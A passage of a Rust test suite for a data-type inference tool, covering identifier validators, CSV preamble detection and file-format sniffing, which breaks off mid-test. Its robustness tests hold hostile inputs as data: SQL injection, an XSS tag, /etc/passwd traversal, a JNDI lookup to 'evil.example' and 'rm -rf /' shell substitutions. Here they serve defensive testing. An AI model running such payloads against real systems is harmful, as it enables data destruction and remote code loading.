fn suggest_ideal_type_flags_a_hash_digest_length_as_a_note_not_a_type_change() {
    let md5s = [
        "d41d8cd98f00b204e9800998ecf8427e",
        "5d41402abc4b2a76b9719d911017c592",
    ];
    let (ideal, note) = suggest_ideal_type(&md5s, "String");
    // Deliberately stays String - there's no checksum backing this, so
    // it must never be promoted to its own confident type the way
    // UUID/IMEI/etc. are.
    assert_eq!(ideal, "String");
    assert!(note.contains("MD5"));
    assert!(note.contains("shape only"));
}

#[test]
fn is_ulid_validates_the_canonical_example_and_rejects_near_misses() {
    // The canonical example from the ULID spec itself.
    assert!(is_ulid("01ARZ3NDEKTSV4RRFFQ69G5FAV"));
    assert!(is_ulid("01arz3ndektsv4rrffq69g5fav")); // lowercase - decoding is case-insensitive
    assert!(!is_ulid("01ARZ3NDEKTSV4RRFFQ69G5FA")); // 25 chars, too short
    assert!(!is_ulid("01ARZ3NDEKTSV4RRFFQ69G5FAVX")); // 27 chars, too long
    assert!(!is_ulid("01ARZ3NDEKTSVILRFFQ69G5FAV")); // contains 'I' - not in Crockford's alphabet
    assert!(!is_ulid("81ARZ3NDEKTSV4RRFFQ69G5FAV")); // first char '8' - overflows the 48-bit timestamp
}

#[test]
fn suggest_ideal_type_recognizes_ulid() {
    let (ideal, note) = suggest_ideal_type(&["01ARZ3NDEKTSV4RRFFQ69G5FAV"], "String");
    assert_eq!(ideal, "ULID");
    assert!(note.contains("ULID"));
}

#[test]
fn suggest_ideal_type_recognizes_uuid_email_ipv4_ipv6_and_url() {
    let (ideal, note) = suggest_ideal_type(
        &[
            "550e8400-e29b-41d4-a716-446655440000",
            "16fd2706-8baf-433b-82eb-8c7fada847da",
        ],
        "String",
    );
    assert_eq!(ideal, "UUID");
    assert!(note.contains("UUID"));

    let (ideal, _) = suggest_ideal_type(&["alice@example.com", "bob@example.org"], "String");
    assert_eq!(ideal, "Email");

    let (ideal, _) = suggest_ideal_type(&["192.168.1.1", "10.0.0.5"], "String");
    assert_eq!(ideal, "IPv4");

    let (ideal, _) = suggest_ideal_type(&["2001:db8::1", "2001:db8::2"], "String");
    assert_eq!(ideal, "IPv6");

    let (ideal, _) =
        suggest_ideal_type(&["https://example.com/a", "http://example.org/b"], "String");
    assert_eq!(ideal, "URL");
}

#[test]
fn is_uuid_rejects_wrong_length_and_non_hex_segments() {
    assert!(is_uuid("550e8400-e29b-41d4-a716-446655440000"));
    assert!(!is_uuid("550e8400-e29b-41d4-a716-44665544000")); // 35 chars
    assert!(!is_uuid("not-a-uuid-at-all-not-a-uuid-at-all"));
}

#[test]
fn is_email_rejects_missing_at_or_dotless_domain() {
    assert!(is_email("user@example.com"));
    assert!(!is_email("user example.com"));
    assert!(!is_email("user@localhost")); // no '.' in domain
    assert!(!is_email("user@@example.com"));
}

#[test]
fn is_email_accepts_real_domains_with_digits_and_hyphens() {
    // Found via a real-world sweep against the "userdata" sample Avro
    // dataset: these are all genuine, currently-in-use domains
    // (163.com is a major Chinese email provider, t-online.de a major
    // German ISP, so-net.ne.jp a real multi-level Japanese domain) -
    // only the final TLD segment needs to be alphabetic, so digits and
    // hyphens earlier in the domain never disqualify it. Locks in a
    // real finding: the dataset's own email column staying untyped
    // turned out to be caused by unrelated empty-string values, not a
    // gap here - this proves that conclusion rather than just
    // asserting it in a comment.
    assert!(is_email("bcollins18@list-manage.com"));
    assert!(is_email("gferguson1h@51.la"));
    assert!(is_email("wpalmer1k@t-online.de"));
    assert!(is_email("afuller9z@163.com"));
    assert!(is_email("acoleman6h@so-net.ne.jp"));
}

#[test]
fn is_url_requires_a_recognized_scheme_and_non_empty_rest() {
    assert!(is_url("https://example.com"));
    assert!(!is_url("example.com"));
    assert!(!is_url("https://"));
}

#[test]
fn is_ipv4_and_is_ipv6_only_match_their_own_grammar() {
    assert!(is_ipv4("127.0.0.1"));
    assert!(!is_ipv4("2001:db8::1"));
    assert!(is_ipv6("2001:db8::1"));
    assert!(!is_ipv6("127.0.0.1"));
}

#[test]
fn is_missing_sentinel_matches_common_placeholder_tokens_case_insensitively() {
    assert!(is_missing_sentinel("NA"));
    assert!(is_missing_sentinel("n/a"));
    assert!(is_missing_sentinel(" Null "));
    assert!(is_missing_sentinel("-"));
    assert!(!is_missing_sentinel("Namibia")); // must not substring-match "NA"
    assert!(!is_missing_sentinel("42"));
}

#[test]
fn is_missing_sentinel_matches_mysql_hive_redshift_backslash_n() {
    // MySQL's SELECT INTO OUTFILE, Hive's default text SerDe, and
    // Redshift's UNLOAD ... NULL AS '\N' all write literal backslash-N
    // for a null field - a real, common convention in cloud-warehouse
    // CSV/TSV exports, not a pandas default like the rest of this list.
    assert!(is_missing_sentinel("\\N"));
    assert!(is_missing_sentinel("\\n")); // matched case-insensitively, like every other entry
    assert!(!is_missing_sentinel("N")); // the backslash is load-bearing, not just the letter
}

// --- Adversarial / robustness tests -----------------------------------
// These exist to prove reliability under hostile input, not just typical
// input: every validator below does byte-level or string-slicing work of
// some kind, and a str-slice at a byte offset that isn't a UTF-8 char
// boundary panics in Rust - a real risk for any function fed arbitrary
// file content. Each case here either (a) proves a specific slicing
// operation is safe by construction, not just by inspection, or (b)
// proves a checksum/grammar check can't be fooled by an off-by-one
// near-miss.

/// A grab-bag of hostile strings: empty, control characters, multi-byte
/// unicode (including 4-byte emoji, to stress anything doing byte
/// arithmetic), injection-style payloads (SQL/shell/template/path), and
/// degenerate near-numeric strings. None of these should make any
/// validator panic, regardless of what they return.
const ADVERSARIAL_STRINGS: &[&str] = &[
    "",
    " ",
    "\0",
    "\0\0\0",
    "\n\t\r",
    "💥",
    "🔥🔥🔥🔥🔥🔥🔥🔥",
    "é",
    "café",
    "café💰100",
    "(café)",
    "(💰100€)",
    "'; DROP TABLE users; --",
    "<script>alert(1)</script>",
    "../../../../etc/passwd",
    "%s%s%s%s%s%n",
    "{}{}{}{}",
    "${jndi:ldap://evil.example/a}",
    "\u{200B}\u{200B}\u{200B}", // zero-width spaces
    "\u{FEFF}",                 // BOM
    "-----------------------------",
    "0000000000000000000000000000",
    "99999999999999999999999999999999999999999999999999999999999999999999999999999999999999999999",
    "-",
    "--",
    "+",
    "++",
    "0x",
    "0b",
    "0o",
    "0xZZZZ",
    ".",
    "..",
    "...",
    "@",
    "@@@@",
    ":::::::::",
    "-.-.-.-.-.-",
    "GB29café1234567890", // IBAN-shaped prefix, multi-byte payload
];

#[test]
fn every_validator_survives_adversarial_input_without_panicking() {
    for s in ADVERSARIAL_STRINGS {
        let _ = is_uuid(s);
        let _ = is_ulid(s);
        let _ = is_email(s);
        let _ = is_url(s);
        let _ = is_ipv4(s);
        let _ = is_ipv6(s);
        let _ = is_cidr(s);
        let _ = is_mac_address(s);
        let _ = is_iban(s);
        let _ = is_credit_card_number(s);
        let _ = is_isbn10(s);
        let _ = is_isbn13(s);
        let _ = is_ean_or_upc(s);
        let _ = is_semver(s);
        let _ = is_embedded_json(s);
        let _ = is_hex_color(s);
        let _ = is_imei(s);
        let _ = is_vin(s);
        let _ = is_jwt(s);
        let _ = base64url_decode(s);
        let _ = is_wkt_geometry(s);
        let _ = is_lat_lon_pair(s);
        let _ = is_cron_expression(s);
        let _ = hash_digest_kind(s);
        let _ = parse_prefixed_int(s);
        let _ = is_missing_sentinel(s);
        let _ = has_leading_zero(s);
        let _ = is_bool_word(s);
        let _ = normalize_numeric_str(s);
        let _ = is_plain_integer_literal(s);
        let _ = matching_date_format(&[s]);
        let _ = matching_time_format(&[s]);
        let _ = suggest_ideal_type(&[s], "String");
    }
}

#[test]
fn every_validator_survives_a_single_extremely_long_value_without_panicking() {
    let long_ascii = "9".repeat(100_000);
    let long_unicode = "é".repeat(50_000);
    for s in [long_ascii.as_str(), long_unicode.as_str()] {
        let _ = is_uuid(s);
        let _ = is_ulid(s);
        let _ = is_email(s);
        let _ = is_cidr(s);
        let _ = is_iban(s);
        let _ = is_credit_card_number(s);
        let _ = is_isbn10(s);
        let _ = is_isbn13(s);
        let _ = is_ean_or_upc(s);
        let _ = is_semver(s);
        let _ = is_embedded_json(s);
        let _ = is_hex_color(s);
        let _ = is_imei(s);
        let _ = is_vin(s);
        let _ = is_jwt(s);
        let _ = base64url_decode(s);
        let _ = is_wkt_geometry(s);
        let _ = is_lat_lon_pair(s);
        let _ = is_cron_expression(s);
        let _ = hash_digest_kind(s);
        let _ = normalize_numeric_str(s);
        let _ = suggest_ideal_type(&[s], "String");
    }
}

#[test]
fn is_iban_never_panics_on_a_multibyte_payload_past_the_ascii_prefix() {
    // "GB29" passes the initial byte-level alphabetic/digit gate, so
    // execution reaches the str-slice at byte offset 4 - this is only
    // safe because that gate guarantees the first 4 bytes are all
    // single-byte ASCII, making offset 4 a real char boundary no matter
    // what multi-byte content follows. Proven here, not just reasoned
    // about: this must return false, not panic.
    assert!(!is_iban("GB29café1234567890"));
    assert!(!is_iban("GB29💰💰💰💰💰💰💰💰"));
    assert!(!is_iban("XX99日本語日本語日本語"));
}

#[test]
fn normalize_numeric_str_never_panics_on_multibyte_content_inside_parens() {
    // The parenthesized-negative path slices at [1..len-1], safe only
    // because starts_with('(')/ends_with(')') guarantee those are
    // single-byte ASCII characters at both ends. The function doesn't
    // judge whether the content is actually numeric - it unconditionally
    // treats "(...)" as a negation and prepends '-' - so "café" comes
    // back as "-café" (which the later i64/f64 parse will correctly
    // reject; that's suggest_ideal_type's job, not this function's).
    let (cleaned, _) = normalize_numeric_str("(café)");
    assert_eq!(cleaned, "-café");
    let (cleaned, is_pct) = normalize_numeric_str("(💰100€)");
    assert_eq!(cleaned, "-💰100");
    assert!(!is_pct);
}

#[test]
fn near_miss_checksums_are_rejected_not_rounded_up() {
    // Every one of these is a real, valid identifier with exactly one
    // character tampered - proving the checksum genuinely discriminates
    // rather than just checking shape/length.
    assert!(!is_iban("GB29NWBK60161331926818")); // last digit off by one
    assert!(!is_credit_card_number("4111111111111110")); // last digit off by one
    assert!(!is_isbn10("0306406151")); // last digit off by one
    assert!(!is_isbn13("9780306406156")); // last digit off by one
    assert!(!is_ean_or_upc("4006381333930")); // last digit off by one
    assert!(!is_imei("490154203237519")); // last digit off by one
    assert!(!is_vin("1HGCM82633A004353")); // check digit off by one
}

#[test]
fn near_miss_shapes_are_rejected_for_uuid_email_ipv4_ipv6_mac() {
    assert!(!is_uuid("550e8400-e29b-41d4-a716-44665544000")); // 35 chars, one short
    assert!(!is_uuid("550e8400e29b41d4a716446655440000")); // no dashes at all
    assert!(!is_uuid("gggggggg-e29b-41d4-a716-446655440000")); // non-hex group
    assert!(!is_email("user@@example.com")); // doubled '@'
    assert!(!is_email("user@example.")); // domain ends in a dot
    assert!(!is_email("user@.com")); // domain starts with a dot
    assert!(!is_ipv4("256.1.1.1")); // octet out of range
    assert!(!is_ipv4("1.2.3")); // only 3 octets
    assert!(!is_ipv4("1.2.3.4.5")); // 5 octets
    assert!(!is_ipv6("2001:db8:1")); // too few groups, no "::"
    assert!(!is_mac_address("00:1A:2B:3C:4D")); // only 5 groups
    assert!(!is_mac_address("00:1A:2B:3C:4D:5E:6F")); // 7 groups
    assert!(!is_mac_address("GG:1A:2B:3C:4D:5E")); // non-hex group
    assert!(!is_hex_color("#12345")); // 5 digits - not a valid length
    assert!(!is_hex_color("123456")); // missing '#'
    // Dot-separated, JWT-shaped, but the segments aren't real base64url
    // JSON - three dots alone must not be enough to claim JWT.
    assert!(!is_jwt("hello.world.foo"));
    assert!(!is_jwt("aGVsbG8.d29ybGQ.Zm9v")); // valid base64url, but decodes to plain text, not JSON
    assert!(!is_lat_lon_pair("999.0,999.0")); // both components out of range
    assert!(!is_lat_lon_pair("45,90")); // plain integers, no decimal signal
    assert!(!is_cidr("192.168.1.0/33")); // prefix out of range for IPv4
    assert!(!is_cidr("192.168.1.0")); // no prefix at all
    assert!(!is_ulid("01ARZ3NDEKTSV4RRFFQ69G5FA")); // 25 chars, too short
    assert!(!is_ulid("81ARZ3NDEKTSV4RRFFQ69G5FAV")); // first char overflows timestamp bits
    assert!(!is_wkt_geometry("CIRCLE(30 10, 5)")); // not a real WKT keyword
    assert!(!is_wkt_geometry("POINT(30 10")); // unbalanced parens
    assert!(!is_cron_expression("60 0 * * *")); // minute out of range
    assert!(!is_cron_expression("0 0 * *")); // only 4 fields
}

#[test]
fn suggest_ideal_type_falls_back_when_a_single_value_breaks_an_otherwise_uniform_column() {
    // suggest_ideal_type requires every value in a column to match a
    // given check (.all(...)) - one broken value must veto the whole
    // column's classification rather than a majority vote deciding it,
    // since a "mostly UUIDs" column is not a trustworthy UUID column.
    let mostly_uuid = [
        "550e8400-e29b-41d4-a716-446655440000",
        "16fd2706-8baf-433b-82eb-8c7fada847da",
        "c56a4180-65aa-42ec-a945-5fd21dec0538",
        "not-a-uuid-at-all",
    ];
    let (ideal, _) = suggest_ideal_type(&mostly_uuid, "String");
    assert_ne!(ideal, "UUID");

    let mostly_ipv4 = ["192.168.1.1", "10.0.0.5", "8.8.8.8", "not-an-ip"];
    let (ideal, _) = suggest_ideal_type(&mostly_ipv4, "String");
    assert_ne!(ideal, "IPv4");
}

#[test]
fn injection_style_payloads_resolve_to_a_safe_fallback_type() {
    // The tool never executes, interprets, or templates these values -
    // they're just opaque bytes to type. Confirms they resolve to a
    // plain, unremarkable type rather than tripping any heuristic into
    // a false positive (or a panic, covered separately above).
    let payloads = [
        "'; DROP TABLE users; --",
        "<script>alert(1)</script>",
        "../../../../etc/passwd",
        "${jndi:ldap://evil.example/a}",
        "$(rm -rf /)",
        "`rm -rf /`",
    ];
    let (ideal, _) = suggest_ideal_type(&payloads, "String");
    assert!(
        matches!(ideal.as_str(), "String" | "enum / category"),
        "expected a safe fallback type, got {ideal}"
    );
}

// --- Boundary-value tests ----------------------------------------
// The near-miss tests above prove a value just past a valid range is
// rejected; these prove the *inclusive* edge of that same range is
// still accepted - the two are not the same claim, and every range
// check in this file uses an inclusive `..=`, which is exactly where
// an off-by-one (`<` vs `<=`) bug would hide. Every boundary value
// here was constructed and independently verified (by hand or via a
// throwaway harness) before being relied on, not assumed to be valid.

#[test]
fn is_ipv4_accepts_the_all_zero_and_all_max_addresses() {
    assert!(is_ipv4("0.0.0.0"));
    assert!(is_ipv4("255.255.255.255"));
}

#[test]
fn is_ipv6_accepts_the_all_zero_and_all_max_addresses() {
    assert!(is_ipv6("::"));
    assert!(is_ipv6("ffff:ffff:ffff:ffff:ffff:ffff:ffff:ffff"));
}

#[test]
fn is_cidr_accepts_the_minimum_and_maximum_prefix_length() {
    assert!(is_cidr("0.0.0.0/0"));
    assert!(is_cidr("255.255.255.255/32"));
    assert!(is_cidr("::/0"));
    assert!(is_cidr("ffff:ffff:ffff:ffff:ffff:ffff:ffff:ffff/128"));
}

#[test]
fn is_credit_card_number_accepts_the_shortest_and_longest_valid_lengths() {
    // Constructed and Luhn-verified via a throwaway harness: 12 and 19
    // digits are the ISO/IEC 7812-1 range this tool accepts.
    assert!(is_credit_card_number("444444444442")); // 12 digits, shortest valid
    assert!(is_credit_card_number("4444444444444444442")); // 19 digits, longest valid
    assert!(!is_credit_card_number("44444444442")); // 11 digits - one short of valid
}

#[test]
fn is_iban_accepts_the_shortest_and_longest_valid_lengths() {
    // Constructed and mod-97-verified via a throwaway harness: 15 and
    // 34 characters are the shortest and longest lengths this tool
    // accepts, matching real IBANs' own length range (Norway's are 15
    // characters, Malta's are 31, the longest issued today).
    assert!(is_iban("GB1800000000000")); // 15 chars, shortest valid
    assert!(is_iban("GB18000000000000000000000000000000")); // 34 chars, longest valid
    assert!(!is_iban("GB180000000000")); // 14 chars - one short of valid
}

#[test]
fn is_lat_lon_pair_accepts_the_exact_range_boundary() {
    assert!(is_lat_lon_pair("90.0,180.0"));
    assert!(is_lat_lon_pair("-90.0,-180.0"));
    assert!(!is_lat_lon_pair("90.1,0.0")); // just past the latitude boundary
    assert!(!is_lat_lon_pair("0.0,180.1")); // just past the longitude boundary
}

#[test]
fn is_cron_expression_accepts_every_fields_exact_min_and_max() {
    assert!(is_cron_expression("0 0 1 1 0")); // every field at its minimum
    assert!(is_cron_expression("59 23 31 12 7")); // every field at its maximum (dow 7 = Sunday, same as 0)
    assert!(!is_cron_expression("0 0 1 1 8")); // one past day-of-week's maximum
}

#[test]
fn suggest_ideal_type_precision_loss_note_boundary_is_exactly_i64_max() {
    // i64::MAX itself fits exactly - no precision-loss note. One past
    // it overflows i64 and triggers the note. This is the actual
    // decision boundary is_plain_integer_literal cares about, not an
    // arbitrary digit count.
    let (ideal, note) = suggest_ideal_type(&["9223372036854775807"], "String"); // i64::MAX
    assert_eq!(ideal, "i64");
    assert!(!note.contains("exceed i64"));

    let (ideal, note) = suggest_ideal_type(&["9223372036854775808"], "String"); // i64::MAX + 1
    assert_eq!(ideal, "f64");
    assert!(note.contains("exceed i64"));
}

#[test]
fn suggest_ideal_type_category_threshold_boundary_on_unique_count() {
    // docs/history documents the category threshold as "<=50 unique
    // values AND a uniqueness ratio under 5%" but neither edge had a
    // test locking in the exact boundary until now. Ratio is held
    // comfortably under 5% for both cases (2.5%/2.55%) - only the
    // *unique value count* crosses the documented <=50 cutoff.
    let at_50: Vec<String> = (0..2000).map(|i| format!("v{}", i % 50)).collect();
    let refs: Vec<&str> = at_50.iter().map(String::as_str).collect();
    let (ideal, _) = suggest_ideal_type(&refs, "String");
    assert_eq!(ideal, "enum / category"); // exactly 50 unique - still within the limit

    let at_51: Vec<String> = (0..2000).map(|i| format!("v{}", i % 51)).collect();
    let refs: Vec<&str> = at_51.iter().map(String::as_str).collect();
    let (ideal, _) = suggest_ideal_type(&refs, "String");
    assert_eq!(ideal, "String"); // one past the limit, even though the ratio is still tiny
}

/// The unique-value count now breaks out of its own scanning loop as
/// soon as it passes 50 (see that loop's own comment for why -
/// avoiding a full `O(n)` hash of every remaining value once the
/// category-detection branch can no longer fire regardless), rather
/// than always scanning every value. That's only a safe optimization
/// if *when* the 51st distinct value is found doesn't matter - this
/// proves it doesn't, using a genuinely large column (100,000 rows)
/// where the 51st distinct value only appears in the very last row,
/// not clustered at the start the way `at_51` above happens to have
/// it. A regression back to an early-exit that fires too eagerly (or
/// a hand-rolled version that miscounts) would most likely surface
/// as exactly this shape failing while `at_51` above still passes.
#[test]
fn suggest_ideal_type_finds_a_late_appearing_51st_unique_value() {
    let mut values: Vec<String> = (0..99_999).map(|i| format!("v{}", i % 50)).collect();
    values.push("a-genuinely-new-value".to_string());
    let refs: Vec<&str> = values.iter().map(String::as_str).collect();
    let (ideal, _) = suggest_ideal_type(&refs, "String");
    assert_eq!(ideal, "String");
}

#[test]
fn suggest_ideal_type_category_threshold_boundary_on_ratio() {
    // Unique count held constant at 10 (well under the 50-value cap) -
    // only the uniqueness *ratio* crosses the documented "<5%" cutoff.
    // The check is a strict `<`, so exactly 5.0% must NOT count.
    let at_5_pct: Vec<String> = (0..200).map(|i| format!("v{}", i % 10)).collect(); // 10/200 = 5.0% exactly
    let refs: Vec<&str> = at_5_pct.iter().map(String::as_str).collect();
    let (ideal, _) = suggest_ideal_type(&refs, "String");
    assert_eq!(ideal, "String"); // exactly 5% - not under it, so this must not count

    let just_under_5_pct: Vec<String> = (0..201).map(|i| format!("v{}", i % 10)).collect(); // 10/201 ~= 4.975%
    let refs: Vec<&str> = just_under_5_pct.iter().map(String::as_str).collect();
    let (ideal, _) = suggest_ideal_type(&refs, "String");
    assert_eq!(ideal, "enum / category"); // just under 5% - now it counts
}

// --- Preamble-row detection tests -----------------------------------
// Found via real-world testing (Ask A Manager's salary survey CSV, and
// independently the HPI Pollock benchmark's own file_preamble.csv
// fixture) rather than reasoned about in advance - both showed the
// exact same shape: a title/banner row above the real header. See
// detect_preamble_rows's doc comment for the exact structural signal.

fn preamble_rows(csv_text: &str) -> usize {
    let mut tmp = TempFile::new().unwrap();
    std::io::Write::write_all(&mut tmp, csv_text.as_bytes()).unwrap();
    detect_preamble_rows(tmp.path(), CsvDialect::DEFAULT)
}

#[test]
fn detect_preamble_rows_finds_a_single_banner_row() {
    let csv = "Banner text here,,,,\nid,name,age,city,country\n1,Alice,30,NYC,US\n";
    assert_eq!(preamble_rows(csv), 1);
}

#[test]
fn detect_preamble_rows_finds_a_multi_row_preamble() {
    let csv = "PREAMBLE,,,\n,,,\nid,name,age,city\n1,Alice,30,NYC\n";
    assert_eq!(preamble_rows(csv), 2);
}

#[test]
fn detect_preamble_rows_finds_nothing_on_a_clean_csv() {
    let csv = "id,name,age\n1,Alice,30\n2,Bob,40\n";
    assert_eq!(preamble_rows(csv), 0);
}

#[test]
fn detect_preamble_rows_does_not_misfire_on_a_single_column_file() {
    // Every leading row here is "mostly empty" by field count (1 of 1
    // fields populated), but there's only ever one field at all - the
    // >= 2 fields requirement exists specifically to keep this from
    // being misread as a preamble.
    let csv = "id\n1\n2\n3\n";
    assert_eq!(preamble_rows(csv), 0);
}

#[test]
fn detect_preamble_rows_does_not_misfire_when_the_real_header_has_a_blank_column() {
    // A real header can legitimately have an unnamed column (a
    // duplicate/unlabeled field). The confirming row here is NOT fully
    // populated, so this must not be mistaken for a preamble - the
    // safe direction is a false negative, not a false positive.
    let csv = "id,name,,age\n1,Alice,x,30\n";
    assert_eq!(preamble_rows(csv), 0);
}

#[test]
fn detect_preamble_rows_is_capped_at_max_preamble_scan() {
    // Ten leading mostly-empty rows in a row is far more than any real
    // banner/preamble pattern seen in practice - this must not treat
    // an oddly-shaped file as one giant preamble.
    let mut csv = String::new();
    for _ in 0..10 {
        csv.push_str("x,,\n");
    }
    csv.push_str("id,name,age\n1,Alice,30\n");
    assert_eq!(preamble_rows(&csv), 0);
}

// --- Signal B: metadata/row-count line ahead of a stable data body --
// Found in three real files during a real-world sweep against the HPI
// Pollock benchmark's own crawled-CSV survey - a scientific/numeric
// export where line 1 is a row count, not a header (real shape:
// "868\n0,0.0\n0.0025,0.0992676486197\n..."). Signal A above can't
// catch this: "868" is a real, non-empty value, not padding.

#[test]
fn detect_preamble_rows_finds_a_row_count_line_before_stable_data() {
    let csv = "868\n0,0.0\n0.0025,0.099\n0.005,0.197\n0.0075,0.293\n0.01,0.387\n";
    assert_eq!(preamble_rows(csv), 1);
}

#[test]
fn detect_preamble_rows_does_not_misfire_when_the_body_is_not_stable() {
    // Only the first two body rows share a field count; the third
    // diverges (a genuinely ragged file, not a metadata-line pattern) -
    // this must not be mistaken for signal B, since "stable" requires
    // every scanned body row to agree, not just the first neighbor.
    let csv = "868\n0,0.0\n0.0025,0.099\n0.005,0.197,extra\n0.0075,0.293\n";
    assert_eq!(preamble_rows(csv), 0);
}

#[test]
fn detect_preamble_rows_does_not_misfire_on_a_genuinely_single_column_file() {
    // Every row here (including the first) has exactly 1 field - a
    // real single-column dataset, not a metadata line ahead of a
    // wider body. leading_total == body_total, so signal B must not
    // fire (there's no mismatch to detect in the first place).
    let csv = "868\n1\n2\n3\n4\n";
    assert_eq!(preamble_rows(csv), 0);
}

#[test]
fn detect_preamble_rows_requires_at_least_three_corroborating_body_rows() {
    // Only 2 rows total (1 candidate + 1 body row) - not enough
    // corroboration to trust a field-count mismatch as signal B,
    // regardless of how consistent that single body row looks.
    let csv = "868\n0,0.0\n";
    assert_eq!(preamble_rows(csv), 0);
}

#[test]
fn detect_preamble_rows_does_not_error_on_an_empty_file() {
    assert_eq!(preamble_rows(""), 0);
}

#[test]
fn detect_preamble_rows_only_needs_a_prefix_not_the_whole_file() {
    // A banner row + real header, then far more data than the 256 KiB
    // prefix `detect_preamble_rows` reads - detection must still fire
    // off the head of the file alone (it never inspects past the
    // first MAX_PREAMBLE_SCAN + 1 records), and the wide body proves
    // it isn't quietly parsing everything anyway.
    let mut csv = String::from("Annual salary survey - do not edit,,,\nid,name,city\n");
    for i in 0..20_000 {
        csv.push_str(&format!("{i},person{i},{}\n", "x".repeat(40)));
    }
    assert!(csv.len() > 256 * 1024);
    assert_eq!(preamble_rows(&csv), 1);
}

#[test]
fn columns_from_csv_skip_rows_matches_manual_preamble_removal() {
    let with_preamble = "Banner,,,,\nid,name,age\n1,Alice,30\n2,Bob,40\n";
    let mut tmp = TempFile::new().unwrap();
    std::io::Write::write_all(&mut tmp, with_preamble.as_bytes()).unwrap();

    let cols = columns_from_csv(tmp.path(), None, CsvDialect::DEFAULT, 1, 3).unwrap();
    let names: Vec<&str> = cols.iter().map(|c| c.name.as_str()).collect();
    assert_eq!(names, vec!["id", "name", "age"]);
    assert_eq!(cols[0].sample_values, vec!["1", "2"]);
}

#[test]
fn columns_from_csv_skip_rows_past_everything_yields_an_empty_table_not_an_error() {
    let tiny = "id,name\n1,Alice\n";
    let mut tmp = TempFile::new().unwrap();
    std::io::Write::write_all(&mut tmp, tiny.as_bytes()).unwrap();

    let cols = columns_from_csv(tmp.path(), None, CsvDialect::DEFAULT, 100, 3).unwrap();
    assert!(cols.is_empty());
}

// --- Content-sniffing tests ---------------------------------------
// sniff_format only ever runs when the extension already failed to
// name a format, so these test it directly against synthetic byte
// buffers rather than through detect_format/run - real end-to-end
// proof that a specific extensionless *file* round-trips through the
// full reader pipeline lives in tests/integration.rs instead. Every
// magic number below was checked against its reader crate's own
// source (see the doc comments on sniff_format/SAS7BDAT_MAGIC), not
// assumed - the same discipline this file's other heuristics follow.

fn sniff_bytes(bytes: &[u8]) -> Option<InputFormat> {
    let mut tmp = TempFile::new().unwrap();
    std::io::Write::write_all(&mut tmp, bytes).unwrap();
    sniff_format(tmp.path())
}

fn sniff_matches(bytes: &[u8], expected: &str) {
    let got = sniff_bytes(bytes).unwrap_or_else(|| panic!("expected a match for {expected}"));
    assert_eq!(got.as_str(), expected);
}

#[test]
fn sniff_format_recognizes_every_fixed_magic_number() {
    sniff_matches(b"SQLite format 3\x00rest of the file...", "sqlite");
    sniff_matches(b"Obj\x01\x04\x14avro.codec...", "avro");
    sniff_matches(b"ARROW1\x00\x00rest...", "arrow");
    sniff_matches(b"\x93NUMPY\x01\x00rest...", "npy");
    sniff_matches(
        &[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1, 0, 0],
        "xlsx",
    );

    let mut sas = SAS7BDAT_MAGIC.to_vec();
    sas.extend_from_slice(b"...rest of a real header");
    sniff_matches(&sas, "sas7bdat");

    sniff_matches(b"$FL2rest of a real SPSS header...", "spss");
    sniff_matches(b"$FL3rest of a real SPSS header (zsav)...", "spss");
    sniff_matches(b"%PDF-1.4 rest of a real PDF header...", "pdf");

    // ORC's own header magic ("ORC") plus a plausible trailing
    // postscript-length byte that actually fits within the file.
    let mut orc = b"ORC".to_vec();
    orc.extend_from_slice(&[0u8; 20]);
    orc.push(5); // postscript length: 5 + 4 <= file_len (28)
    sniff_matches(&orc, "orc");
}

#[test]
fn sniff_format_does_not_match_orc_on_header_alone() {
    // "ORC" opens the buffer, but the trailing byte - read as a
    // postscript length - claims more bytes than the file actually
    // has left, the exact false-positive shape (ordinary text that
    // happens to start with "ORC") this two-ended check exists to
    // rule out.
    let mut not_orc = b"ORC just three letters, not a real file".to_vec();
    let last = not_orc.len() - 1;
    not_orc[last] = 255; // 255 + 4 far exceeds this short buffer's length
    assert_ne!(sniff_bytes(&not_orc).map(|f| f.as_str()), Some("orc"));
}

#[test]
fn sniff_format_recognizes_parquet_only_with_a_matching_header_and_footer() {
    let mut valid = b"PAR1".to_vec();
    valid.extend_from_slice(b"...fake row groups and footer metadata here...");
    valid.extend_from_slice(b"PAR1");
    sniff_matches(&valid, "parquet");

    // Header matches but the footer doesn't - not a real Parquet file
    // (a truncated download, or something else that happens to open
    // with "PAR1"), so this must not match.
    let mut truncated = b"PAR1".to_vec();
    truncated.extend_from_slice(b"...cut off mid-file, no footer magic");
    assert!(sniff_bytes(&truncated).is_none());
}

#[test]
fn sniff_format_recognizes_both_stata_container_shapes() {
    sniff_matches(b"<stata_dta><header>...", "stata");

    // Binary format: release byte (102-116) + byte-order byte (0-2).
    sniff_matches(&[114, 1, 0, 0, 0, 0, 0, 0], "stata");

    // A release byte outside the binary range (117+ is XML-only, so a
    // bare byte 117 here is neither a real binary release nor the
    // literal "<stata_dta>" tag) must not match.
    assert!(sniff_bytes(&[117, 1, 0, 0, 0, 0, 0, 0]).is_none());
    // Byte-order byte out of range (only 0/1/2 are real).
    assert!(sniff_bytes(&[114, 5, 0, 0, 0, 0, 0, 0]).is_none());
}

#[test]
fn sniff_format_recognizes_dbase_only_with_every_field_consistent() {
    // version=0x03 (dBase III), date=2026-08-20, num_records=3,
    // header_len=193, record_len=33 - a real, internally consistent
    // dBase header (the same shape as tests/fixtures/sample.dbf).
    let valid: [u8; 12] = [0x03, 126, 8, 20, 3, 0, 0, 0, 193, 0, 33, 0];
    sniff_matches(&valid, "dbase");

    // Same bytes but an impossible month (13) - a coincidental match
    // on the version byte alone must not be enough.
    let mut bad_month = valid;
    bad_month[2] = 13;
    assert!(sniff_bytes(&bad_month).is_none());

    // Same bytes but an unrecognized version byte.
    let mut bad_version = valid;
    bad_version[0] = 0x99;
    assert!(sniff_bytes(&bad_version).is_none());

    // Same bytes but a header length too short to be real (< 32).
    let mut bad_header_len = valid;
    bad_header_len[8] = 10;
    bad_header_len[9] = 0;
    assert!(sniff_bytes(&bad_header_len).is_none());
}

#[test]
fn sniff_format_disambiguates_zip_based_formats_by_their_entry_names() {
    let mut xlsx = b"PK\x03\x04".to_vec();
    xlsx.extend_from_slice(b"...junk...xl/workbook.xml...more junk...");
    sniff_matches(&xlsx, "xlsx");

    let mut ods = b"PK\x03\x04".to_vec();
    ods.extend_from_slice(b"mimetypeapplication/vnd.oasis.opendocument.spreadsheet");
    sniff_matches(&ods, "xlsx");

    let mut npz = b"PK\x03\x04".to_vec();
    npz.extend_from_slice(b"...junk...scores.npy...more junk...");
    sniff_matches(&npz, "npz");

